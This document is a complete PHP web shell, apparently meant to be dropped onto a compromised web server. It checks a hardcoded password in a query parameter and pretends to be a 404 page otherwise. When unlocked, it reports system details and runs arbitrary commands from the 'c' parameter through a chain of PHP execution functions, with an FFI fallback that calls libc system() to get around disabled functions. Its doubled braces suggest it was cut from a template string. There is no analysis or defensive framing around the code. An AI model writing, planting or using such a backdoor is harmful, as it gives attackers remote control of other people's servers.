<?php $k="ProgrammerHandal2027"; if(!isset($_GET["k"])||$_GET["k"]!==$k){{exit("404");}}
@error_reporting(0);
echo "GCBT-RCE-OK|".php_uname()."|DF:".(($d=@ini_get("disable_functions"))?$d:"-")."|FFI:".(extension_loaded("ffi")?"1":"0")."|";
if(isset($_GET["c"])){{ $c=$_GET["c"]; $o=null;
if(function_exists("shell_exec")){{$o=@shell_exec($c);}}
elseif(function_exists("system")){{ob_start();@system($c);$o=ob_get_clean();}}
elseif(function_exists("passthru")){{ob_start();@passthru($c);$o=ob_get_clean();}}
elseif(function_exists("exec")){{$r=array();@exec($c." 2>&1",$r);$o=implode("\n",$r);}}
elseif(function_exists("popen")){{$h=@popen($c,"r");$o=@fread($h,65536);@pclose($h);}}
if(($o===null||trim($o)==="")&&extension_loaded("ffi")){{ try{{ FFI::cdef("int system(const char *command);")->system($c." > ".__DIR__."/ffipwn.txt 2>&1"); echo "FFI-WRITTEN|"; }}catch(Throwable $e){{ echo "FFI-FAIL|"; }} }}
echo ($o===null?"":$o); }}
